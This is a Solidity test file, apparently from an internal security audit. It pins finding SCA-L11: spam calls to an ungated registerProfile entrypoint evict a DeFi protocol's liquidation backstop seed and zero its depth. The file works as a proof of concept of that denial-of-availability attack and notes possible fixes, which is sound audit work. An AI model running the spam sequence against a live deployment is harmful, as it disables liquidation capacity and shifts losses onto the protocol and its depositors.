// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

import {LiqQueue} from "../../contracts/LiqQueue.sol";
import {LiquidationEscrow} from "../../contracts/LiquidationEscrow.sol";
import {Transmuter} from "../../contracts/Transmuter.sol";
import {LqProfileRegistry} from "../../contracts/LqProfileRegistry.sol";
import {TranchePotAdapter} from "../../contracts/TranchePotAdapter.sol";
import {MembraneToken} from "../../contracts/lib/Tokenfactory.sol";

import {MockCollateralI} from "../invariants/TransmuterInvariants.t.sol";

/// @title  SCA-L11 — the ungated `LqProfileRegistry` profile surface evicts the
///         production liquidation backstop's seed leg
///
/// @notice THE RULE. change-control N12 (owner ruling 2026-09-17): a contract
///         split off from another inherits the ORIGINAL contract's caller set.
///         Where the split leaves an entrypoint reachable by callers who could
///         never reach it before, the left-behind precondition has to be priced.
///
/// @notice THE ORIGIN. `LqProfileRegistry` is PORT-ONLY (no Rust analogue). It
///         was born as a STANDALONE "registry + invariant fuzz" harness
///         (`82905694`, 2026-07-21) whose `registerProfile` / `deposit` /
///         `seedNative` / `fundPot` / `reelect` are deliberately permissionless
///         and deliberately pull NO token — `amount` is a self-declared number
///         and `Profile`/`Member` carry no owner field
///         (`contracts/LqProfileRegistry.sol:121-152, 307, 378, 411, 424, 691`).
///         The PRODUCTION leg book (`legElect`, `onlyLiquidator`) was merged
///         into the SAME contract later (`ed6b06a6`, 2026-07-25) and shares
///         `slotRegistry` / `slotProfileTotal` / `legActive` with the harness
///         surface. The sweep
///         `docs/SPLIT-CONTRACT-AUTHORIZATION-SWEEP-2026-09-17.md` (SCA-L11)
///         recorded that by CODE-TRACE ONLY; per the N10 rule ("I was wrong
///         every time I argued a security property instead of testing it")
///         that is not evidence. This file is the evidence.
///
/// @notice WHAT IT PINS (present behaviour on the CURRENT tree — this is NOT a
///         fix, no `contracts/` file was touched):
///
///          production seed path          ungated harness path
///          ─────────────────────         ───────────────────────────────
///          Transmuter.toggleLqBid        <anyone>.registerProfile(...)
///            → LiqQueue.submitVirtualBid   :307   no caller gate
///            → lqRegistry.legElect         :1108  no ERC20 pull
///                (onlyLiquidator)          :338-341 self-declared `amount`
///            → _seedVirtual        :467
///            → _placeSeedLeg       :515-534         :347-366
///                       ╲                        ╱
///                        ╲                      ╱
///                 slotRegistry[_slot(asset,tier)]   — SHARED, cap C = 32 (:94)
///                 displacement-by-size (`_smallest`) — SHARED
///                       │
///                 legActive[seedId][asset] = false
///                       │
///                 _seedDepthOf → 0                  (:853-860)
///                       │
///                 _legDepth(VIRT) = min(legSlotTotal, seedDepth) = 0 (:1394-1404)
///                       │
///                 legDepthAt / legSupply → 0  ⇒  LiqQueue.liquidate's slot
///                 walk gives the VIRT leg a zero pro-rata share (:1482-1489)
///                       │
///                 the Transmuter-backed backstop never pays for that tier
///
/// @notice N10 ATTACKER DIRECTION AND COST. The adversary wants
///         `seedDepthOf(asset, tier)` — and therefore the queue's believed VIRT
///         depth at that tier — to move DOWN to ZERO, so a liquidation that
///         should have been absorbed by the Transmuter pot finds no bid and the
///         protocol eats the shortfall on a position it could have cleared. The
///         cost is 32 `registerProfile` calls' GAS AND NOTHING ELSE: the
///         contract pulls no token on any of the five ungated entrypoints, so
///         the attacker's declared `1_000e18` principals are free, and
///         `test_SCA_L11_theAttackIsFree_noTokenIsEverPulled` pins that the
///         attacker's CDT balance is exactly zero before and after.
///
/// @notice WHAT THIS IS NOT. Not an overstatement/insolvency bug. The fake
///         profiles never enter the leg book (`legSlots`), so they are never
///         credited collateral and never draw pot CDT; `beliefOf <=
///         trueContribOf` still holds. This is an AVAILABILITY defect against
///         our own backstop, and `03-KNOWN-BY-DESIGN.md:233-241` blesses
///         permissionless registration only on the never-overstate invariant —
///         it does not cover slot eviction.
///
/// @notice WHICH ASSERTION FLIPS WHEN THE FIX LANDS. Owner options recorded in
///         the sweep are (1) gate the five harness entrypoints to
///         `onlyLiquidator` / delete them from the deployed contract, or (2)
///         give the seed leg a reserved, non-evictable registry seat.
///
///         The four SEED tests below —
///         `test_SCA_L11_control_healthySeedIsActiveAndFills`,
///         `test_SCA_L11_ungatedProfileSpamEvictsLiveSeed_andZeroesVirtualDepth`,
///         `test_SCA_L11_liquidationLosesTheTransmuterBackstop`, and
///         `test_SCA_L11_preFilledSlot_newSeedIsBornPaused` — are sensitive to
///         BOTH options:
///           * Under option (1) the 32 `registry.registerProfile(...)` calls in
///             `_spamSlotToCapacity` begin to REVERT, so that helper must be
///             wrapped in `vm.expectRevert` and the eviction-outcome
///             assertions in the three non-control tests above collapse to
///             their "before" values (the seed is never displaced).
///           * Under option (2) the calls still succeed but the seed keeps its
///             seat: `assertFalse(seedActive)` → `assertTrue`,
///             `assertEq(registry.seedDepthOf(ATOM, TIER), 0)` → `== SEED`,
///             `assertEq(q.virtualDepthAt(ATOM, TIER), 0)` → `== SEED`, and
///             `test_SCA_L11_liquidationLosesTheTransmuterBackstop`'s
///             `received == ESCROWED` → `received == ESCROWED + SEED` with the
///             tranche ledger DECREMENTED instead of untouched.
///         Either way `test_SCA_L11_control_healthySeedIsActiveAndFills`
///         (which never calls `_spamSlotToCapacity`) must stay green — it is
///         the "the fix did not sever the honest path" bound.
///
///         `test_SCA_L11_theAttackIsFree_noTokenIsEverPulled` and
///         `test_SCA_L11_theOtherUngatedEntrypointsAreOpenToo` touch NO seed —
///         they only exercise the five ungated entrypoints' cost and
///         reachability. They are sensitive to option (1) ONLY: gating those
///         entrypoints makes their `registerProfile` / `deposit` /
///         `seedNative` / `fundPot` / `reelect` calls revert, so they too need
///         `vm.expectRevert` wrapping. Option (2) changes only the seed's
///         eviction resistance, not entrypoint reachability, so both tests
///         pass UNCHANGED under it.
///
/// @dev    REAL WIRING, NO MOCKS on the pieces that matter: real
///         `LqProfileRegistry` + real `LiqQueue` (+ `LiquidationEscrow`) + real
///         `Transmuter` + real `TranchePotAdapter`, wired exactly as
///         `script/DeployFullSystem.s.sol:1053-1078` wires them
///         (`initialize(tranchePotAdapter)`, `setLiquidator(liqQueue)`,
///         `setVirtualSeeder(transmuter)`, `transmuter.setLqRegistry`,
///         `transmuter.setLiquidationConsumer(liqQueue)`,
///         `liqQueue.setLqBackstop(registry, transmuter)`). The fixture shape
///         mirrors `test/Hp50SharedPrincipal.t.sol:73-140`; only the CDP /
///         collateral side is stubbed, which is upstream of everything asserted
///         here (the queue is driven directly from its wired `positionsContract`
///         exactly as `LiquidationEngine` drives it in production).
abstract contract N12LqProfileSeedEvictionBase is Test {
    LiqQueue internal q;
    LiquidationEscrow internal esc;
    Transmuter internal tr;
    LqProfileRegistry internal registry;
    TranchePotAdapter internal adapter;
    MembraneToken internal cdt;
    MembraneToken internal paired;
    MembraneToken internal wethTok;
    MembraneToken internal wbtcTok;
    MembraneToken internal atomTok;
    MockCollateralI internal collateral;

    address internal constant OWNER = address(0xA11CE);
    address internal constant GOV = address(0xB0B);
    address internal constant ENGINE = address(0xE11); // the queue's positionsContract
    address internal constant POS_OWNER = address(0x2222);

    address internal constant ALICE = address(0xA1); // transmuter depositor (the backstop)
    address internal constant BOB = address(0xB1); // transmuter depositor (pot ballast)
    address internal constant NAT = address(0xC1); // ordinary escrowed bidder
    address internal constant ATTACKER = address(0xBAD); // holds nothing, ever

    bytes32 internal constant WETH = bytes32("WETH");
    bytes32 internal constant WBTC = bytes32("WBTC");
    bytes32 internal constant ATOM = bytes32("ATOM");

    uint256 internal constant TIER = 1;
    uint256 internal constant SEED = 100e18; // the transmuter's aggregate election
    uint256 internal constant ESCROWED = 20e18; // an ordinary bid beside it
    uint256 internal constant FAKE = 1_000e18; // self-declared, costs nothing

    // =================================================================
    // Setup — mirrors script/DeployFullSystem.s.sol:1053-1078
    // =================================================================

    function setUp() public {
        vm.warp(1 days);
        cdt = new MembraneToken("CDT", "CDT", OWNER);
        paired = new MembraneToken("Paired", "PAIR", OWNER);
        wethTok = new MembraneToken("WETH", "WETH", OWNER);
        wbtcTok = new MembraneToken("WBTC", "WBTC", OWNER);
        atomTok = new MembraneToken("ATOM", "ATOM", OWNER);
        collateral = new MockCollateralI();

        Transmuter.TConfig memory cfg = Transmuter.TConfig({
            discounts_contract: address(0),
            cdp_contract: address(0xCDD),
            collateral_contract: address(collateral),
            acquisition_contract: address(0xACC),
            revenue_distributor: address(0xDDD),
            cdt_denom: bytes32("CDT"),
            paired_asset_denom: bytes32("USDC"),
            usage_fee: 1e16,
            affiliate_fee: 0,
            send_swap_fee: false,
            revenue_distributor_fee_percentage: 1e17,
            max_management_fee: 1e17,
            switching_period: 14 days,
            switching_execution_window: 2 days
        });
        tr = new Transmuter(OWNER, GOV, cfg, IERC20(address(cdt)), IERC20(address(paired)));
        registry = new LqProfileRegistry(OWNER, GOV);
        adapter = new TranchePotAdapter(address(cdt), address(tr));

        LiqQueue.Config memory qcfg = LiqQueue.Config({
            positionsContract: address(0),
            osmosisProxyContract: address(0),
            waitingPeriod: 1 days,
            bidAsset: IERC20(address(0)),
            minimumBid: 1_000,
            maximumWaitingBids: 4
        });
        esc = new LiquidationEscrow(IERC20(address(cdt)), address(this));
        q = new LiqQueue(OWNER, GOV, IERC20(address(cdt)), qcfg, address(esc));
        esc.setQueue(address(q));

        vm.startPrank(OWNER);
        q.initialize(ENGINE);
        registry.initialize(address(adapter)); // F1 external-pot mode
        registry.setLiquidator(address(q));
        registry.setVirtualSeeder(address(tr));
        tr.setLqRegistry(address(registry));
        tr.setLiquidationConsumer(address(q));
        q.setLqBackstop(address(registry), address(tr));

        cdt.grantRole(cdt.MINTER_ROLE(), OWNER);
        cdt.grantRole(cdt.BURNER_ROLE(), address(q));
        cdt.grantRole(cdt.BURNER_ROLE(), address(esc));
        cdt.grantRole(cdt.BURNER_ROLE(), address(tr));
        wethTok.grantRole(wethTok.MINTER_ROLE(), OWNER);
        wbtcTok.grantRole(wbtcTok.MINTER_ROLE(), OWNER);
        atomTok.grantRole(atomTok.MINTER_ROLE(), OWNER);

        q.addQueue(WETH, 3, 1_000_000e18, IERC20(address(wethTok)));
        q.addQueue(WBTC, 3, 1_000_000e18, IERC20(address(wbtcTok)));
        q.addQueue(ATOM, 3, 1_000_000e18, IERC20(address(atomTok)));

        cdt.mint(ALICE, 10_000e18);
        cdt.mint(BOB, 10_000e18);
        cdt.mint(NAT, 10_000e18);
        vm.stopPrank();
        // ATTACKER is funded with NOTHING on purpose.
    }

    // -----------------------------------------------------------------
    // Helpers
    // -----------------------------------------------------------------

    function _enter(address u, bytes32 asset, bool junior, uint256 amount) internal {
        bytes32[] memory a = new bytes32[](1);
        bool[] memory j = new bool[](1);
        uint256[] memory v = new uint256[](1);
        a[0] = asset;
        j[0] = junior;
        v[0] = amount;
        vm.startPrank(u);
        cdt.approve(address(tr), amount);
        tr.enterVault(u, amount, 0, a, j, v, bytes32(0));
        vm.stopPrank();
    }

    /// @dev Unelected tranche stake so the HP-51 `pot x 80%` ceiling is never
    ///      the binding constraint (that clamp has its own tests in
    ///      `test/Hp50SharedPrincipal.t.sol`); this file is about the SEED LEG.
    function _fatPot() internal {
        _enter(BOB, WBTC, false, 500e18);
    }

    /// @dev The PRODUCTION seed: Transmuter.toggleLqBid -> LiqQueue
    ///      .submitVirtualBid -> lqRegistry.legElect (onlyLiquidator) ->
    ///      _seedVirtual -> _placeSeedLeg. Returns the lazily-created aggregate
    ///      VIRT profile id (`_seedVirtual` takes `profileCount++`,
    ///      `contracts/LqProfileRegistry.sol:474`; there is no public
    ///      `seedIdPlus1` view, so it is captured here).
    function _productionSeed(uint256 amount) internal returns (uint256 seedId) {
        seedId = registry.profileCount();
        vm.prank(ALICE);
        tr.toggleLqBid(WETH, true, ATOM, TIER, amount);
    }

    /// @dev An ordinary escrowed bid on the SAME slot, so a liquidation still
    ///      has something to eat after the backstop is gone — it makes the loss
    ///      quantitative instead of "the walk did nothing".
    function _escrowedBid(uint256 amount) internal {
        vm.startPrank(NAT);
        cdt.approve(address(esc), amount);
        q.submitBid(ATOM, TIER, amount, address(0));
        vm.stopPrank();
    }

    /// @dev THE UNGATED SURFACE. `registerProfile` is `external` with no caller
    ///      gate and pulls no ERC20 (`contracts/LqProfileRegistry.sol:307-372`).
    ///      The combo dedupe (`:318-320`) keys on the WHOLE (assets, tiers)
    ///      tuple, so each call pads a DISTINCT dummy leg to stay unique — the
    ///      technique already used by `test/Hp50SharedPrincipal.t.sol:704-716`.
    ///      `assets` must be strictly ascending (`:341`); the dummies are small
    ///      integers and `bytes32("ATOM")` is left-aligned, so the dummy sorts
    ///      first.
    function _spamSlotToCapacity(uint256 n) internal {
        bytes32[] memory assets = new bytes32[](2);
        uint256[] memory tiers = new uint256[](2);
        assets[1] = ATOM;
        tiers[0] = TIER;
        tiers[1] = TIER;
        for (uint256 i = 0; i < n; ++i) {
            assets[0] = bytes32(uint256(0x1000 + i));
            vm.prank(ATTACKER);
            registry.registerProfile(assets, tiers, 0 /* PHY */, FAKE + i);
        }
    }

    /// @dev `legActive[id][asset]` via the only public read of it.
    function _seedLegActive(uint256 seedId) internal view returns (bool active) {
        (,, active) = registry.getProfileLeg(seedId, 0);
    }

    /// @dev Drive the queue from its wired `positionsContract`, exactly as
    ///      `LiquidationEngine` STEP 4 does (collateral is pre-funded by the
    ///      engine's Step 3 in production — `LiqQueue.sol:1336-1364`).
    /// @dev [REMEDIATION C3 parity] Production never sends a caller-chosen
    ///      collateral amount uncapped: it sizes what it seizes off
    ///      `q.totalBidSupply(asset)` — `consumeCdt = min(maxAmount, supply)`
    ///      (`LiquidationEngine.sol:1792-1794`) — then converts to collateral
    ///      by price, or 1:1 when no distinct collateral/credit price is
    ///      available (`LiquidationEngine.sol:1799-1801`'s fallback branch,
    ///      which is what applies here — this LiqQueue-level fixture carries
    ///      no oracle/price context). A helper that instead sent a FIXED
    ///      amount larger than what the queue could actually consume made
    ///      `LiqQueue.sol:1425`'s `mulDiv(sentAmount, f.consume, wantTotal)`
    ///      hand the bidder collateral disproportionate to the CDT it paid.
    function _walk(uint256 maxAmount) internal returns (uint256 sold, uint256 received) {
        uint256 supply = q.totalBidSupply(ATOM);
        uint256 sentAmount = maxAmount < supply ? maxAmount : supply;
        vm.prank(OWNER);
        atomTok.mint(address(q), sentAmount);
        vm.prank(ENGINE);
        (sold, received) = q.liquidate(ATOM, maxAmount, sentAmount, POS_OWNER);
    }
}

/// @notice Cases 1 and 2 of the SCA-L11 sweep: the healthy control (a live
///         production seed fills as designed) followed by the eviction attack
///         that knocks it out via the ungated `registerProfile` surface.
contract N12LqProfileSeedEviction_ControlAndEvictionTest is N12LqProfileSeedEvictionBase {
    // =================================================================
    // 1. CONTROL — the honest path, untouched
    // =================================================================

    /// @notice THE HEALTHY CONTROL, carried all the way to a REAL fill. With no
    ///         attacker in the picture the transmuter's aggregate seed is active,
    ///         advertises its full depth through every read `LiqQueue.liquidate`
    ///         performs, and a liquidation actually DRAWS it: the walk consumes
    ///         `ESCROWED + SEED` and the CDT comes off ALICE's tranche ledger.
    ///         This is the bound the fix must not break.
    function test_SCA_L11_control_healthySeedIsActiveAndFills() public {
        _fatPot();
        _enter(ALICE, WETH, true, 2 * SEED); // headroom: the draw is not the binding edge
        uint256 seedId = _productionSeed(SEED);
        _escrowedBid(ESCROWED);

        assertTrue(_seedLegActive(seedId), "control: the seed leg is active");
        assertEq(registry.seedDepthOf(ATOM, TIER), SEED, "control: seedDepthOf is the full election");
        assertEq(registry.slotRegistryLength(ATOM, TIER), 1, "control: the seed is the slot's only entry");
        assertEq(q.virtualDepthAt(ATOM, TIER), SEED, "control: the queue believes the backstop");

        uint256 stakeBefore = tr.userStakeCdt(ALICE, WETH, true);
        (uint256 sold, uint256 received) = _walk(ESCROWED + SEED);

        assertApproxEqAbs(received, ESCROWED + SEED, 2, "control: the backstop paid its full share");
        // Full consumption in one slot (queue supply == maxAmount here), so
        // the pro-rata `mulDiv(sentAmount, f.consume, wantTotal)` split is
        // exact: the collateral handed out matches 1:1 what was consumed.
        assertApproxEqAbs(sold, ESCROWED + SEED, 2, "control: collateral sold matches the CDT actually consumed 1:1");
        assertLt(tr.userStakeCdt(ALICE, WETH, true), stakeBefore, "control: CDT really came off the tranche ledger");
    }

    // =================================================================
    // 2. THE DEFECT — eviction of a LIVE production seed
    // =================================================================

    /// @notice SCA-L11, PoC form. Healthy first, then 32 free `registerProfile`
    ///         calls from an address that holds nothing take the slot to `C` and
    ///         displace the smallest incumbent — which is the production seed.
    ///         Every depth read `LiqQueue` performs collapses to zero, and
    ///         `reelect` cannot undo it because `slotRegistry` is never shrunk
    ///         (`contracts/LqProfileRegistry.sol:171` is written at `:347,516,
    ///         625,698` and popped NOWHERE) and `reelect` demands
    ///         `reg.length < C` (`:699`).
    function test_SCA_L11_ungatedProfileSpamEvictsLiveSeed_andZeroesVirtualDepth() public {
        _fatPot();
        _enter(ALICE, WETH, true, 2 * SEED);
        uint256 seedId = _productionSeed(SEED);

        // --- HEALTHY CONTROL, asserted before anything is touched. These four
        //     reads are precisely what `LiqQueue.liquidate` consults during a
        //     fill (`LiqQueue.sol:1386-1396, 2198-2204`).
        assertTrue(_seedLegActive(seedId), "before: seed leg active");
        assertEq(registry.seedDepthOf(ATOM, TIER), SEED, "before: seedDepthOf == the election");
        (uint256 vDepthBefore,) = registry.legDepthAt(ATOM, TIER, registry.potUsable(), registry.biddingEscrowTotalOf());
        assertEq(vDepthBefore, SEED, "before: legDepthAt reports the backstop");
        (uint256 vSupplyBefore,) = registry.legSupply(ATOM, 3, registry.potUsable(), registry.biddingEscrowTotalOf());
        assertEq(vSupplyBefore, SEED, "before: legSupply reports the backstop");
        assertEq(q.virtualDepthAt(ATOM, TIER), SEED, "before: the queue believes it");

        // --- THE ATTACK. 32 calls: 31 fill the slot to C = 32 alongside the
        //     seed, the 32nd finds the slot full and displaces `_smallest(reg)`
        //     — the seed, at SEED < FAKE (`:355-365`).
        uint256 cap = registry.C();
        _spamSlotToCapacity(cap);
        assertEq(registry.slotRegistryLength(ATOM, TIER), cap, "the slot is pinned at C");

        // --- THE OUTCOME. The seed's leg is paused; every consequent read is 0.
        assertFalse(_seedLegActive(seedId), "AFTER: legActive[seed][ATOM] flipped false");
        assertEq(registry.seedDepthOf(ATOM, TIER), 0, "AFTER: _seedDepthOf returns 0 (:853-860)");
        (uint256 vDepthAfter,) = registry.legDepthAt(ATOM, TIER, registry.potUsable(), registry.biddingEscrowTotalOf());
        assertEq(vDepthAfter, 0, "AFTER: legDepthAt - the number read during a fill - is 0");
        (uint256 vSupplyAfter,) = registry.legSupply(ATOM, 3, registry.potUsable(), registry.biddingEscrowTotalOf());
        assertEq(vSupplyAfter, 0, "AFTER: legSupply is 0 across every tier of the asset");
        assertEq(q.virtualDepthAt(ATOM, TIER), 0, "AFTER: the queue no longer believes the backstop");
        assertEq(q.virtualBidSupply(ATOM), 0, "AFTER: and not at any other premium either");

        // The depositor's own bid record is untouched — the capital is still
        // committed and still believed BY THE LEG BOOK; only the shared seed
        // ledger was knocked out, and `_legDepth` takes the `min` of the two.
        (, uint256 liveBid) = q.virtualBidOf(ATOM, TIER, ALICE, true, WETH);
        assertEq(liveBid, SEED, "the depositor still believes they are bidding - nothing warned them");

        // --- DURABILITY. `reelect` is the documented un-pause and it cannot run.
        vm.prank(ATTACKER);
        vm.expectRevert(LqProfileRegistry.NoRoom.selector);
        registry.reelect(seedId, ATOM);
        vm.prank(ALICE);
        vm.expectRevert(LqProfileRegistry.NoRoom.selector);
        registry.reelect(seedId, ATOM);

        // --- And topping the election UP does not restore it: `_seedVirtual`'s
        //     idp != 0 branch grows `principal` but only patches
        //     `slotProfileTotal` `if (legActive[...])` (`:497-500`), and never
        //     re-places the leg.
        _enter(ALICE, WETH, true, 2 * SEED);
        vm.prank(ALICE);
        tr.toggleLqBid(WETH, true, ATOM, TIER, SEED);
        assertFalse(_seedLegActive(seedId), "PERMANENT: a fresh election does not re-seat the leg");
        assertEq(registry.seedDepthOf(ATOM, TIER), 0, "PERMANENT: depth stays 0 after a top-up");
        assertEq(q.virtualDepthAt(ATOM, TIER), 0, "PERMANENT: the queue still sees nothing");
    }
}

/// @notice Cases 3 and 4 of the SCA-L11 sweep: the real liquidation-time
///         consequence of the eviction, in both the "seed already live" and
///         "slot pre-filled first" orderings.
contract N12LqProfileSeedEviction_ConsequenceTest is N12LqProfileSeedEvictionBase {
    // =================================================================
    // 3. THE CONSEQUENCE — a real liquidation loses the backstop
    // =================================================================

    /// @notice The number that matters to us. Same fixture as the control, same
    ///         liquidation, same collateral — but the slot was spammed first.
    ///         `LiqQueue.liquidate` gives the VIRT leg a zero pro-rata share
    ///         (`LqProfileRegistry.legConsume` computes `vPart` from
    ///         `_legDepth`, `:1482-1489`), so the walk consumes ONLY the
    ///         ordinary escrowed bid and the transmuter's pot is never drawn.
    ///         Delta vs the control: `SEED` of liquidation capacity, gone.
    function test_SCA_L11_liquidationLosesTheTransmuterBackstop() public {
        _fatPot();
        _enter(ALICE, WETH, true, 2 * SEED);
        _productionSeed(SEED);
        _escrowedBid(ESCROWED);
        assertEq(q.virtualDepthAt(ATOM, TIER), SEED, "healthy before the spam");

        _spamSlotToCapacity(registry.C());

        uint256 stakeBefore = tr.userStakeCdt(ALICE, WETH, true);
        uint256 potBefore = cdt.balanceOf(address(tr));

        // Ask for the SAME total the control test consumed in full. With the
        // seed evicted, `q.totalBidSupply(ATOM)` is now only the escrowed bid
        // (SEED's leg supply is 0), so `_walk` sizes `sentAmount` down to
        // `ESCROWED` — exactly as `LiquidationEngine` would, since it never
        // seizes more collateral than the queue can actually consume.
        (uint256 sold, uint256 received) = _walk(ESCROWED + SEED);

        assertEq(received, ESCROWED, "ONLY the ordinary escrowed bid was consumed");
        assertEq(
            sold,
            ESCROWED,
            "collateral sold is capped to what the CDT actually bought - NOT the full ESCROWED + SEED request"
        );
        assertEq(
            tr.userStakeCdt(ALICE, WETH, true), stakeBefore, "the transmuter backstop was never drawn"
        );
        assertEq(cdt.balanceOf(address(tr)), potBefore, "not one wei left the pot");

        // The fake profiles won nothing: they are not in the leg book, so this
        // is an AVAILABILITY defect, not an extraction one.
        assertEq(registry.legBidCount(ATOM, TIER, false), 1, "the spam never entered the VIRT leg book");
        assertEq(registry.legBidCount(ATOM, TIER, true), 0, "nor the PHY leg book");
        assertEq(atomTok.balanceOf(ATTACKER), 0, "the attacker was paid no collateral");
        assertEq(cdt.balanceOf(ATTACKER), 0, "and no CDT");
    }

    // =================================================================
    // 4. THE OTHER DIRECTION — pre-fill the slot, the seed is DOA
    // =================================================================

    /// @notice The attack does not need to race a live seed. Fill the slot to
    ///         `C` FIRST and the production seed created afterwards never
    ///         activates at all: `_placeSeedLeg`'s full-slot branch sets
    ///         `legActive[id][asset] = false` when the seed cannot out-size the
    ///         smallest incumbent (`contracts/LqProfileRegistry.sol:526-533`).
    ///         The depositor's `toggleLqBid` SUCCEEDS and emits — nothing tells
    ///         them their bid is inert.
    function test_SCA_L11_preFilledSlot_newSeedIsBornPaused() public {
        _fatPot();
        _spamSlotToCapacity(registry.C());
        assertEq(registry.slotRegistryLength(ATOM, TIER), registry.C(), "slot pre-filled to C");

        _enter(ALICE, WETH, true, SEED);
        uint256 seedId = _productionSeed(SEED); // succeeds, silently inert

        assertFalse(_seedLegActive(seedId), "the seed leg was born paused");
        assertEq(registry.seedDepthOf(ATOM, TIER), 0, "zero depth from birth");
        assertEq(q.virtualDepthAt(ATOM, TIER), 0, "the queue never sees the backstop");
        (, uint256 liveBid) = q.virtualBidOf(ATOM, TIER, ALICE, true, WETH);
        assertEq(liveBid, SEED, "but the depositor's bid record says they are bidding SEED");

        vm.prank(ALICE);
        vm.expectRevert(LqProfileRegistry.NoRoom.selector);
        registry.reelect(seedId, ATOM);
    }
}

/// @notice Cases 5 and 6 of the SCA-L11 sweep: the N10 cost bound (the attack
///         pulls no token) and completeness across the other ungated
///         entrypoints the sweep named.
contract N12LqProfileSeedEviction_CostTest is N12LqProfileSeedEvictionBase {
    // =================================================================
    // 5. THE COST SIDE OF THE N10 LINE
    // =================================================================

    /// @notice N10 cost bound, pinned rather than argued. The attacker declares
    ///         32 x `FAKE` (> 32,000e18) of principal while holding ZERO CDT and
    ///         granting ZERO allowance: `registerProfile` never calls
    ///         `transferFrom` — the file's only `IERC20` use is the pot READ.
    ///         The attack's whole price is gas.
    function test_SCA_L11_theAttackIsFree_noTokenIsEverPulled() public {
        assertEq(cdt.balanceOf(ATTACKER), 0, "attacker starts with nothing");
        assertEq(cdt.allowance(ATTACKER, address(registry)), 0, "and approves nothing");

        _spamSlotToCapacity(registry.C());

        assertEq(cdt.balanceOf(ATTACKER), 0, "attacker still holds nothing");
        assertEq(cdt.balanceOf(address(registry)), 0, "the registry holds no CDT either");
        assertEq(registry.slotRegistryLength(ATOM, TIER), registry.C(), "yet the slot is fully occupied");
        assertGe(registry.slotProfileTotalOf(ATOM, TIER), 32 * FAKE, "with >32,000e18 of declared, unfunded depth");
    }

    /// @notice Completeness on the ungated set the sweep named: the other four
    ///         entrypoints are reachable by the same nobody-address and also pull
    ///         no token (`deposit :378`, `seedNative :411`, `fundPot :424`,
    ///         `reelect :691`). `reelect` is included in the eviction tests
    ///         above; the three value-shaped ones are pinned here.
    function test_SCA_L11_theOtherUngatedEntrypointsAreOpenToo() public {
        _fatPot(); // so the external pot ceiling below is a NON-ZERO number

        bytes32[] memory assets = new bytes32[](1);
        uint256[] memory tiers = new uint256[](1);
        assets[0] = ATOM;
        tiers[0] = TIER;

        vm.startPrank(ATTACKER);
        uint256 id = registry.registerProfile(assets, tiers, 0, FAKE);
        registry.deposit(id, FAKE); // tops up a profile it does not own
        registry.seedNative(ATOM, TIER, FAKE); // self-declared native depth
        registry.fundPot(FAKE); // self-declared internal pot
        vm.stopPrank();

        assertEq(cdt.balanceOf(ATTACKER), 0, "not one wei was pulled by any of them");
        assertEq(registry.nativeTotalOf(ATOM, TIER), FAKE, "seedNative wrote unfunded native depth");
        assertEq(registry.pot(), FAKE, "fundPot wrote unfunded internal pot");
        // The internal pot is inert in production: `initialize(tranchePotAdapter)`
        // put the registry in F1 EXTERNAL-pot mode, so `_potUsable` reads the
        // adapter, not `pot` (`contracts/LqProfileRegistry.sol:1700-1714`).
        assertEq(
            registry.potUsable(),
            (adapter.usableCdt() * registry.USABLE_NUM()) / registry.USABLE_DEN(),
            "external-pot mode: the ceiling is the REAL transmuter pot"
        );
        // Not just `!=` (which would also pass at 0): the real, adapter-backed
        // ceiling must be strictly BELOW what the fake internal `pot` would
        // yield (FAKE * 80% = 800e18, far above anything `_fatPot()` can back).
        assertLt(
            registry.potUsable(),
            (registry.pot() * registry.USABLE_NUM()) / registry.USABLE_DEN(),
            "the fake internal pot does NOT inflate the fill ceiling"
        );
    }
}
